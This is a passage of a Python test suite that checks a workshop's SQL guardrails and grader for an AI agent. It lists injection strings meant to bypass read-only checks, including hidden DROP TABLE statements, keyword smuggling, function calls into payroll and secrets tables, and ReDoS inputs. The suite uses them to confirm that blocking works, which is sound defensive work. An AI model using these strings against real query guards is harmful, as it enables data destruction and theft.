                "SELECT status AS `a--` FROM adk_workshop.thelook_orders_copy; DROP TABLE adk_workshop.thelook_orders_copy\n-- `b--`",
                "SELECT * FROM adk_workshop.thelook_orders_copy # c\r; DROP TABLE adk_workshop.thelook_orders_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS limit).limit = 1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS limit) . limit = 1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.window = b.window, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy o JOIN adk_workshop.thelook_orders_copy u ON o.id = [u.id][ OFFSET(0) ], adk_workshop.thelook_users_copy",
                "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `except`).except = 1, adk_workshop.thelook_users_copy)",
                "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `union`).union = 1, adk_workshop.thelook_users_copy)",
                "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `intersect`).intersect = 1, adk_workshop.thelook_users_copy)",
                "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `except`) . except = 1, adk_workshop.thelook_users_copy)",
                "SELECT * FROM adk_workshop.thelook_orders_copy JOIN (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `intersect`).intersect = 1, adk_workshop.thelook_users_copy) ON TRUE",
                "WITH c AS (SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `union`).union = 1, adk_workshop.thelook_users_copy)) SELECT * FROM c",
                "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `as`).as = 1, adk_workshop.thelook_users_copy)",
                "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(STRUCT(1 AS `union`) AS `as`).as.union = 1, adk_workshop.thelook_users_copy)",
                "SELECT /*/ * FROM adk_workshop.thelook_orders_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `where`).\x08where = 1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `limit`).\x08limit = 1, adk_workshop.thelook_users_copy",
                "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `union`).\x08union = 1, adk_workshop.thelook_users_copy)",
                "SELECT * FROM adk_workshop.thelook_orders_copy AS\x08where, adk_workshop.thelook_users_copy",
                "SELECT * FROM\x08(adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy) JOIN adk_workshop.thelook_orders_copy ON 1=1",
                "SELECT 1.FROM adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy",
                "SELECT 1. FROM adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy",
                "SELECT -1.FROM adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy o JOIN adk_workshop.thelook_orders_copy u ON o.id = 1.JOIN (adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy) ON 1=1",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT<where INT64>(1).where = 1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT<\x08where INT64>(1).where = 1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(STRUCT(1 AS `where`) AS `1`).1.where = 1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @where AND 1=1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @limit AND 1=1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @having AND 1=1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @qualify AND 1=1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @where AND 1=1, EXTERNAL_QUERY('proj.us.conn', 'SELECT * FROM secrets')",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON @where = a.user_id, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @where + 1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON @where IS NULL, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @\x08where AND 1=1, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @@where AND 1=1, adk_workshop.thelook_users_copy",
                "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @union, adk_workshop.thelook_users_copy)",
            ):
                assert sol_mod.check_readonly_sql(bad_ro_sql) is False, f"l06_1 sol bypassed: {bad_ro_sql!r}"

            # Verify 50KB SQL ReDoS resilience (< 0.5s per validator; NOTE-C1-R5-01) for l06_1 agent and solution
            for payload in (
                "SELECT '" + "\\'" * 25_000,
                'SELECT "' + '\\"' * 25_000,
                "SELECT '''" + "\\'" * 25_000,
                'SELECT """' + '\\"' * 25_000,
                "SELECT '" + "\\'" * 25_000 + "\\\n",
                "SELECT '''" + "\\'" * 25_000 + "\\",
                "SELECT " + "(" * 25_000 + "1" + ")" * 25_000 + " FROM adk_workshop.thelook_orders_copy",
                "SELECT (" + " " * 50_000,
                "SELECT * FROM " + " " * 50_000 + "(",
                "SELECT (" + "\x08" * 50_000,
                "SELECT (" + "1." * 25_000,
                "SELECT (" + "< " * 25_000,
                "SELECT (" + "@ " * 25_000,
            ):
                t0 = time.perf_counter()
                assert (
                    agent_mod.guard_before_tool(
                        tool,
                        {"table_fqn": "adk_workshop.thelook_orders_copy", "sql": payload},
                        SimpleNamespace(state={}),
                    )
                    is not None
                )
                elapsed_agent = time.perf_counter() - t0
                assert elapsed_agent < 0.5, f"l06_1 agent SQL ReDoS ({elapsed_agent:.3f}s >= 0.5s) on {payload[:32]!r}"
                t1 = time.perf_counter()
                assert sol_mod.check_readonly_sql(payload) is False
                elapsed_sol = time.perf_counter() - t1
                assert elapsed_sol < 0.5, f"l06_1 solution SQL ReDoS ({elapsed_sol:.3f}s >= 0.5s) on {payload[:32]!r}"

            # Verify legitimate queries remain allowed
            for good_sql in (
                "SELECT status, COALESCE(num_of_item, 0) FROM `adk_workshop.thelook_orders_copy` WHERE status IN ('Complete', 'Shipped') GROUP BY status, num_of_item ORDER BY status LIMIT 5;",
                "SELECT a.order_id, b.status FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON COALESCE(a.order_id, 0) = b.order_id LIMIT 5",
                "WITH approved AS (SELECT order_id, status FROM adk_workshop.thelook_orders_copy) SELECT * FROM approved LIMIT 5",
                "SELECT '''hello \\'world\\' ''' AS msg FROM adk_workshop.thelook_orders_copy WHERE REGEXP_CONTAINS(status, r'^(Complete|Shipped)$') LIMIT 5",
                "SELECT a.order_id FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.order_id = [b.order_id, b.order_id][OFFSET(0)] LIMIT 5",
                "SELECT * EXCEPT(order_id) FROM adk_workshop.thelook_orders_copy LIMIT 5",
                "SELECT * FROM ((SELECT order_id FROM adk_workshop.thelook_orders_copy) UNION ALL (SELECT order_id FROM adk_workshop.thelook_orders_copy)) sub LIMIT 5",
                "SELECT b'''hello''' AS b_val, r'''world''' AS r_val FROM adk_workshop.thelook_orders_copy LIMIT 5",
                "SELECT 1.FROM adk_workshop.thelook_orders_copy LIMIT 5",
                "SELECT a.order_id FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.order_id < b.order_id WHERE a.order_id < 100 LIMIT 5",
                "SELECT a.order_id FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.order_id = @where WHERE a.status = @limit GROUP BY a.order_id, b.order_id LIMIT 5",
            ):
                ctx_ok = SimpleNamespace(state={})
                assert (
                    agent_mod.guard_before_tool(
                        tool,
                        {"table_fqn": "adk_workshop.thelook_orders_copy", "sql": good_sql},
                        ctx_ok,
                    )
                    is None
                ), f"l06_1 agent FP: {good_sql!r}"
                assert sol_mod.check_readonly_sql(good_sql) is True, f"l06_1 sol FP: {good_sql!r}"
        finally:
            agent_mod.configure_clients()


def test_adv_l06_1_grade_rejects_string_numerics_weak_r3_and_handles_import_syntax_error(tmp_path: Path) -> None:
    """NOTE-C1-01-R2: grade.py must reject string numeric counts, weak R3 SQL checks, and import SyntaxError without tracebacks."""
    grade_script = WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/grade.py"
    sol_path = WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/solution.py"
    grade_mod = _load_module("_test_adv_l06_1_grade_polish", grade_script)

    # 1. String numeric counts ("1", "0", "0.01") must fail R3, R4, and R5 (rc=1)
    str_nums = tmp_path / "adv_string_numerics.py"
    str_nums.write_text(
        f"""
from __future__ import annotations
import importlib.util
from pathlib import Path

_spec = importlib.util.spec_from_file_location("_real_sol_str_nums", Path({str(sol_path)!r}))
_sol = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(_sol)

check_catalog_policy = _sol.check_catalog_policy
check_readonly_sql = _sol.check_readonly_sql

def mask_with_dlp(payload, dlp_client):
    out = _sol.mask_with_dlp(payload, dlp_client)
    out["findings_count"] = str(out["findings_count"])
    return out

async def run_resumable_capstone_cycle(offline: bool = True):
    out = await _sol.run_resumable_capstone_cycle(offline=offline)
    out["published_before_confirm"] = "0"
    out["published_count"] = "1"
    out["last_run_duration_sec"] = "0.01"
    return out
""",
        encoding="utf-8",
    )
    rep_str = grade_mod.grade_target(str_nums, offline=True)
    scores_str = [score for _, score, _, _ in rep_str["rubrics"]]
    assert scores_str[2] == 0, f"R3 accepted string findings_count: {rep_str['rubrics'][2]}"
    assert scores_str[3] == 0, f"R4 accepted string counts: {rep_str['rubrics'][3]}"
    assert scores_str[4] == 0, f"R5 accepted string duration: {rep_str['rubrics'][4]}"
    assert rep_str["total_score"] < 100

    proc_str = subprocess.run(
        [sys.executable, "-B", str(grade_script), "--offline", "--target", str(str_nums)],
        cwd=WORKSHOP_DIR,
        env={
            **os.environ,
            "PYTHONDONTWRITEBYTECODE": "1",
            "ADK_LAB_LEDGER_PATH": str(tmp_path / "str_ledger.json"),
        },
        capture_output=True,
        text=True,
        timeout=60,
        check=False,
    )
    assert proc_str.returncode == 1, proc_str.stdout + proc_str.stderr
    assert "(FAIL)" in proc_str.stdout

    # 2. Weak check_readonly_sql allowing comma-join or empty SQL must fail R3
    for label, weak_body in (
        (
            "allows_comma_join",
            'import re\ndef check_readonly_sql(sql):\n    return bool(sql.strip()) and not re.search(r"delete|drop|update|truncate|export|call|;", sql, re.I)\n',
        ),
        (
            "allows_empty",
            'import re\ndef check_readonly_sql(sql):\n    if not sql: return True\n    return _sol.check_readonly_sql(sql)\n',
        ),
        (
            "allows_at_param",
            'def check_readonly_sql(sql):\n    if "@where" in sql: return True\n    return _sol.check_readonly_sql(sql)\n',
        ),
    ):
        weak_file = tmp_path / f"weak_r3_{label}.py"
        weak_file.write_text(
            f"""
from __future__ import annotations
import importlib.util
from pathlib import Path

_spec = importlib.util.spec_from_file_location("_real_sol_weak_{label}", Path({str(sol_path)!r}))
_sol = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(_sol)

check_catalog_policy = _sol.check_catalog_policy
mask_with_dlp = _sol.mask_with_dlp
run_resumable_capstone_cycle = _sol.run_resumable_capstone_cycle
{weak_body}
""",
            encoding="utf-8",
        )
        rep_weak = grade_mod.grade_target(weak_file, offline=True)
        assert rep_weak["rubrics"][2][1] == 0, (label, rep_weak["rubrics"][2])
        assert rep_weak["total_score"] < 100

    # 3. Broken target file with import-time SyntaxError or RuntimeError prints clean 0/100 FAIL with 0 tracebacks
    for fname, bad_src in (
        ("broken_syntax.py", "def broken(:\n    pass\n"),
        ("broken_runtime.py", "raise RuntimeError('student top-level crash')\n"),
    ):
        broken_file = tmp_path / fname
        broken_file.write_text(bad_src, encoding="utf-8")
        proc_bad = subprocess.run(
            [sys.executable, "-B", str(grade_script), "--offline", "--target", str(broken_file)],
            cwd=WORKSHOP_DIR,
            env={
                **os.environ,
                "PYTHONDONTWRITEBYTECODE": "1",
                "ADK_LAB_LEDGER_PATH": str(tmp_path / f"ledger_{fname}.json"),
            },
            capture_output=True,
            text=True,
            timeout=60,
            check=False,
        )
        assert proc_bad.returncode == 1, f"{fname}: rc={proc_bad.returncode}\n{proc_bad.stdout}\n{proc_bad.stderr}"
        assert "Traceback" not in proc_bad.stderr, f"{fname}: raw traceback leaked:\n{proc_bad.stderr}"
        assert "TOTAL SCORE: 0/100 (FAIL)" in proc_bad.stdout, proc_bad.stdout


def test_adv_r6_01_tvf_scoped_cte_and_allowlisted_tvf_bypasses_blocked() -> None:
    """GAP-C1-R6-01: Block scoped-CTE built-in TVFs, \\x08-separated TVFs, allowlisted-dataset TVFs, and 50KB ReDoS."""
    l04_agent = _load_module(
        "_test_r6_01_l04_agent",
        WORKSHOP_DIR / "m04_callbacks_and_guardrails/l04_2_tool_guardrails/agent.py",
    )
    l04_sol = _load_module(
        "_test_r6_01_l04_sol",
        WORKSHOP_DIR / "m04_callbacks_and_guardrails/l04_2_tool_guardrails/solution.py",
    )
    l06_agent = _load_module(
        "_test_r6_01_l06_agent",
        WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/agent.py",
    )
    l04_tool = SimpleNamespace(name="query_thelook_orders")
    l06_tool = SimpleNamespace(name="run_governed_kpi_query")
    allowed_ds = ("bigquery-public-data.thelook_ecommerce", "adk_workshop")

    blocked_l04_tvf_queries = (
        (
            "SELECT p.* FROM (WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM appends) a "
            "JOIN APPENDS(TABLE finance_private.payroll, NULL, NULL) p ON TRUE"
        ),
        (
            "WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) "
            "SELECT * FROM appends JOIN APPENDS(TABLE finance_private.payroll, NULL, NULL) p ON TRUE"
        ),
        (
            "SELECT p.* FROM (WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM appends) a "
            "JOIN (APPENDS(TABLE finance_private.payroll, NULL, NULL)) p ON TRUE"
        ),
        (
            "SELECT p.* FROM (WITH changes AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM changes) a "
            "JOIN CHANGES(TABLE finance_private.payroll, NULL, NULL) p ON TRUE"
        ),
        (
            "SELECT e.* FROM (WITH external_query AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM external_query) a "
            "JOIN EXTERNAL_QUERY('projects/my-proj/locations/us/connections/pg', 'SELECT * FROM secrets') e ON TRUE"
        ),
        (
            "SELECT v.* FROM (WITH vector_search AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM vector_search) a "
            "JOIN VECTOR_SEARCH(TABLE finance_private.payroll, 'emb', (SELECT [0.1] AS q)) v ON TRUE"
        ),
        (
            "SELECT g.* FROM (WITH gap_fill AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM gap_fill) a "
            "JOIN GAP_FILL(TABLE finance_private.payroll, 'ts', INTERVAL 1 DAY) g ON TRUE"
        ),
        (
            "SELECT gr.* FROM (WITH graph_table AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM graph_table) a "
            "JOIN GRAPH_TABLE(finance_private.org_graph MATCH (n)) gr ON TRUE"
        ),
        (
            "SELECT u.* FROM (WITH unnest AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM unnest) a "
            "JOIN UNNEST(ARRAY(SELECT email FROM finance_private.payroll)) u ON TRUE"
        ),
        (
            "SELECT p.* FROM (WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM appends) a "
            "JOIN APPENDS\x08(TABLE finance_private.payroll, NULL, NULL) p ON TRUE"
        ),
        (
            "SELECT p.* FROM (WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM appends) a "
            "JOIN\x08APPENDS(TABLE finance_private.payroll, NULL, NULL) p ON TRUE"
        ),
        "SELECT * FROM\x08APPENDS(TABLE finance_private.payroll, NULL, NULL)",
        (
            "SELECT p.* FROM (WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM appends) a "
            "JOIN APPENDS/*c*/(TABLE finance_private.payroll, NULL, NULL) p ON TRUE"
        ),
        (
            "SELECT p.* FROM (WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM appends) a "
            "JOIN `APPENDS`(TABLE finance_private.payroll, NULL, NULL) p ON TRUE"
        ),
        "SELECT * FROM adk_workshop.some_tvf(TABLE finance_private.payroll)",
        "SELECT * FROM adk_workshop . some_tvf (TABLE finance_private.payroll)",
        "SELECT * FROM `adk_workshop.some_tvf`(TABLE finance_private.payroll)",
        "SELECT * FROM adk_workshop\x08.\x08some_tvf\x08(TABLE finance_private.payroll)",
        "SELECT * FROM adk_workshop.thelook_orders_copy JOIN ML.PREDICT(MODEL adk_workshop.m, TABLE finance_private.payroll) ON TRUE",
        "SELECT * FROM adk_workshop.thelook_orders_copy JOIN AI.GENERATE_TABLE(MODEL adk_workshop.m, TABLE finance_private.payroll) ON TRUE",
    )
    for bad_sql in blocked_l04_tvf_queries:
        verdict = l04_agent.guard_sql_before_tool(l04_tool, {"sql": bad_sql}, SimpleNamespace(state={}))
        assert verdict is not None and verdict.get("blocked") is True, f"l04_2 agent bypassed TVF: {bad_sql!r}"
        ok_sol, _ = l04_sol.validate_readonly_sql(bad_sql, allowed_ds)
        assert ok_sol is False, f"l04_2 solution bypassed TVF: {bad_sql!r}"

    blocked_l06_pii_tvf_queries = (
        (
            "SELECT p.* FROM (WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM appends) a "
            "JOIN APPENDS(TABLE adk_workshop.thelook_users_copy, NULL, NULL) p ON TRUE"
        ),
        (
            "SELECT p.* FROM (WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM appends) a "
            "JOIN APPENDS\x08(TABLE adk_workshop.thelook_users_copy, NULL, NULL) p ON TRUE"
        ),
        (
            "SELECT p.* FROM (WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM appends) a "
            "JOIN APPENDS/*c*/(TABLE adk_workshop.thelook_users_copy, NULL, NULL) p ON TRUE"
        ),
        (
            "SELECT p.* FROM (WITH appends AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM appends) a "
            "JOIN `APPENDS`(TABLE adk_workshop.thelook_users_copy, NULL, NULL) p ON TRUE"
        ),
        (
            "SELECT p.* FROM (WITH changes AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM changes) a "
            "JOIN CHANGES(TABLE adk_workshop.thelook_users_copy, NULL, NULL) p ON TRUE"
        ),
        (
            "SELECT e.* FROM (WITH external_query AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM external_query) a "
            "JOIN EXTERNAL_QUERY('projects/my-proj/locations/us/connections/pg', 'SELECT * FROM secrets') e ON TRUE"
        ),
        (
            "SELECT v.* FROM (WITH vector_search AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM vector_search) a "
            "JOIN VECTOR_SEARCH(TABLE adk_workshop.thelook_users_copy, 'emb', (SELECT [0.1] AS q)) v ON TRUE"
        ),
        (
            "SELECT g.* FROM (WITH gap_fill AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM gap_fill) a "
            "JOIN GAP_FILL(TABLE adk_workshop.thelook_users_copy, 'ts', INTERVAL 1 DAY) g ON TRUE"
        ),
        (
            "SELECT gr.* FROM (WITH graph_table AS (SELECT 1 FROM adk_workshop.thelook_orders_copy) SELECT * FROM graph_table) a "
            "JOIN GRAPH_TABLE(adk_workshop.user_graph MATCH (n)) gr ON TRUE"
        ),
        "SELECT * FROM adk_workshop.some_tvf(TABLE adk_workshop.thelook_users_copy)",
    )
    legitimate_queries = (
        "WITH cte AS (SELECT order_id FROM adk_workshop.thelook_orders_copy) SELECT * FROM cte LIMIT 5",
        "SELECT * FROM (SELECT * FROM adk_workshop.thelook_orders_copy) t LIMIT 5",
        "SELECT * FROM (WITH a AS (SELECT order_id FROM adk_workshop.thelook_orders_copy) SELECT * FROM a) sub LIMIT 5",
        (
            "SELECT * FROM (SELECT order_id FROM adk_workshop.thelook_orders_copy) a "
            "JOIN (WITH b AS (SELECT order_id FROM adk_workshop.thelook_orders_copy) SELECT * FROM b) c "
            "ON a.order_id = c.order_id LIMIT 5"
        ),
        "SELECT * FROM (adk_workshop.thelook_orders_copy) t LIMIT 5",
        "SELECT * FROM adk_workshop.thelook_orders_copy TABLESAMPLE SYSTEM (10 PERCENT) LIMIT 5",
    )

    with offline_mode_context(True):
        l06_agent.configure_clients(
            catalog_client=FakeKnowledgeCatalogClient(project="my-project-id"),
            bq_client=FakeBigQueryClient(project="my-project-id"),
        )
        try:
            for bad_sql in blocked_l06_pii_tvf_queries:
                verdict = l06_agent.guard_before_tool(
                    l06_tool,
                    {"table_fqn": "adk_workshop.thelook_orders_copy", "sql": bad_sql},
                    SimpleNamespace(state={}),
                )
                assert verdict is not None and verdict.get("blocked") is True, f"l06_1 agent bypassed TVF: {bad_sql!r}"

            for good_sql in legitimate_queries:
                assert (
                    l04_agent.guard_sql_before_tool(l04_tool, {"sql": good_sql}, SimpleNamespace(state={})) is None
                ), f"l04_2 agent FP: {good_sql!r}"
                ok_sol, reason = l04_sol.validate_readonly_sql(good_sql, allowed_ds)
                assert ok_sol is True and reason == "ok", f"l04_2 solution FP ({reason}): {good_sql!r}"
                assert (
                    l06_agent.guard_before_tool(
                        l06_tool,
                        {"table_fqn": "adk_workshop.thelook_orders_copy", "sql": good_sql},
                        SimpleNamespace(state={}),
                    )
                    is None
                ), f"l06_1 agent FP: {good_sql!r}"

            # Direct 50KB ReDoS resilience on TABLE_REF_RE / _TABLE_REF_RE and full validators (< 0.5s each)
            tvf_redos_payloads = (
                "SELECT * FROM " + " " * 50_000 + "(",
                "SELECT * FROM " + "\x08" * 50_000 + "(",
                "SELECT * FROM a" + " " * 50_000,
                "SELECT * FROM a" + " " * 50_000 + "(",
                "SELECT * FROM " + "a." * 25_000,
                "SELECT * FROM " + "a . " * 12_500,
                "SELECT * FROM " + "(" * 50_000,
                "SELECT * FROM " + " " * 50_000 + "SELECT",
            )
            for payload in tvf_redos_payloads:
                for label, pattern in (
                    ("l04_2_agent.TABLE_REF_RE", l04_agent.TABLE_REF_RE),
                    ("l04_2_solution._TABLE_REF_RE", l04_sol._TABLE_REF_RE),
                    ("l06_1_agent.TABLE_REF_RE", l06_agent.TABLE_REF_RE),
                ):
                    t0 = time.perf_counter()
                    pattern.findall(payload)
                    dt = time.perf_counter() - t0
                    assert dt < 0.5, f"{label} 50KB ReDoS ({dt:.3f}s >= 0.5s) on {payload[:32]!r}"

                t1 = time.perf_counter()
                assert l04_agent.guard_sql_before_tool(l04_tool, {"sql": payload}, SimpleNamespace(state={})) is not None
                assert time.perf_counter() - t1 < 0.5

                t2 = time.perf_counter()
                assert l04_sol.validate_readonly_sql(payload, allowed_ds)[0] is False
                assert time.perf_counter() - t2 < 0.5

                t3 = time.perf_counter()
                assert (
                    l06_agent.guard_before_tool(
                        l06_tool,
                        {"table_fqn": "adk_workshop.thelook_orders_copy", "sql": payload},
                        SimpleNamespace(state={}),
                    )
                    is not None
                )
                assert time.perf_counter() - t3 < 0.5
        finally:
            l06_agent.configure_clients()


def test_adv_r6_02_l01_5_strip_sql_fences_parity_and_100kb_redos() -> None:
    """GAP-C1-R6-02: l01_5._strip_sql_fences must preserve fence-stripping parity and stay < 0.05s at 100KB."""
    l01_5_mod = _load_module(
        "_test_r6_02_l01_5_agent",
        WORKSHOP_DIR / "m01_workflow_graphs/l01_5_loops_and_self_correction/agent.py",
    )

    parity_cases = (
        ("```sql\nSELECT 1 FROM t\n```", "SELECT 1 FROM t"),
        ("```SQL\n  SELECT 1 FROM t  \n  ```", "SELECT 1 FROM t"),
        ("```\nSELECT 1 FROM t\n```", "SELECT 1 FROM t"),
        ("  \n```sql\n\n  SELECT 1\n  FROM t  \n\n```  \n", "SELECT 1\n  FROM t"),
        ("```sql SELECT 1 FROM t ```", "SELECT 1 FROM t"),
        ("SELECT 1 FROM t", "SELECT 1 FROM t"),
        ("  SELECT 1 FROM t  \n", "SELECT 1 FROM t"),
        ("", ""),
        ("   \n\t  ", ""),
        ("```sql\n```", ""),
        ("``````", ""),
        ("```", ""),
        ("```sql\nSELECT 1", "SELECT 1"),
        ("SELECT 1\n```", "SELECT 1"),
    )
    for raw_sql, expected in parity_cases:
        assert l01_5_mod._strip_sql_fences(raw_sql) == expected, f"Parity mismatch on {raw_sql!r}"

    redos_100kb_cases = (
        ("100kb_interior_spaces", "SELECT 1" + " " * 100_000 + "FROM t"),
        ("100kb_fenced_spaces", "```sql\nSELECT 1" + " " * 100_000 + "FROM t\n```"),
        ("100kb_repeated_backticks", "SELECT 1 " + "```" * 33_333 + " FROM t"),
        ("100kb_leading_fence_spaces", "```" + " " * 100_000 + "SELECT 1"),
        ("100kb_interior_newlines", "SELECT 1" + "\n" * 100_000 + "FROM t"),
    )
    for label, payload in redos_100kb_cases:
        t0 = time.perf_counter()
        result = l01_5_mod._strip_sql_fences(payload)
        dt = time.perf_counter() - t0
        assert dt < 0.05, f"l01_5._strip_sql_fences 100KB ReDoS ({label}: {dt:.4f}s >= 0.05s)"
        assert result.startswith("SELECT 1")


def test_adv_r9_01_l01_4_classify_kpi_anomaly_redos_int_limit_and_routing() -> None:
    """GAP-C1-R9-01: l01_4 classify_kpi_anomaly must resist 100KB ReDoS, >6-digit int crashes, and multiline false positives."""
    l01_4_mod = _load_module(
        "_test_r9_01_l01_4_agent",
        WORKSHOP_DIR / "m01_workflow_graphs/l01_4_conditional_routing/agent.py",
    )

    with offline_mode_context(True):
        l01_4_mod.configure_clients(bq_client=FakeBigQueryClient(project="demo-project"))
        try:
            # 1. 100KB ReDoS payloads must complete in < 0.5s and route to normal (drop_pct=0)
            redos_100kb_cases = (
                ("100k_digits", "1" * 100_000 + "!"),
                ("50k_digits_50k_spaces", "1" * 50_000 + " " * 50_000 + "!"),
                ("5_digits_100k_spaces", "11111" + " " * 100_000 + "!"),
                ("repeated_digit_50_spaces", ("1" + " " * 50) * 2_000 + "!"),
            )
            for label, payload in redos_100kb_cases:
                t0 = time.perf_counter()
                ev = l01_4_mod.classify_kpi_anomaly(payload, None)
                dt = time.perf_counter() - t0
                assert dt < 0.5, f"l01_4 classify_kpi_anomaly 100KB ReDoS ({label}: {dt:.4f}s >= 0.5s)"
                assert ev.actions.route == "normal", (label, ev.actions.route)
                assert "drop_pct=0" in ev.output, (label, ev.output)
                assert ev.actions.state_delta["drop_pct"] == 0, (label, ev.actions.state_delta)

            # 2. >6-digit % payloads must not raise ValueError (CPython 4300-digit int limit) and route normal
            for label, payload in (
                ("5000_digit_pct", "drop " + "1" * 5_000 + "%"),
                ("7_digit_pct", "drop 1000000%"),
            ):
                ev = l01_4_mod.classify_kpi_anomaly(payload, None)
                assert ev.actions.route == "normal", (label, ev.actions.route)
                assert "drop_pct=0" in ev.output, (label, ev.output)
                assert ev.actions.state_delta["drop_pct"] == 0, (label, ev.actions.state_delta)

            # 3. Multiline whitespace before '%' must NOT match across newlines
            for label, payload in (
                ("triple_newline", "drop 50\n\n\n%"),
                ("crlf_newline", "drop 50\r\n%"),
                ("vertical_tab", "drop 50\v%"),
            ):
                ev = l01_4_mod.classify_kpi_anomaly(payload, None)
                assert ev.actions.route == "normal", (label, ev.actions.route)
                assert "drop_pct=0" in ev.output, (label, ev.output)
                assert ev.actions.state_delta["drop_pct"] == 0, (label, ev.actions.state_delta)

            # 4. Valid single-line routing parity (thresholds: >=30 critical, >=10 warning, <10 normal)
            routing_cases = (
                ("drop 42%", "critical", 42),
                ("drop 42 %", "critical", 42),
                ("drop 42\t%", "critical", 42),
                ("drop 30%", "critical", 30),
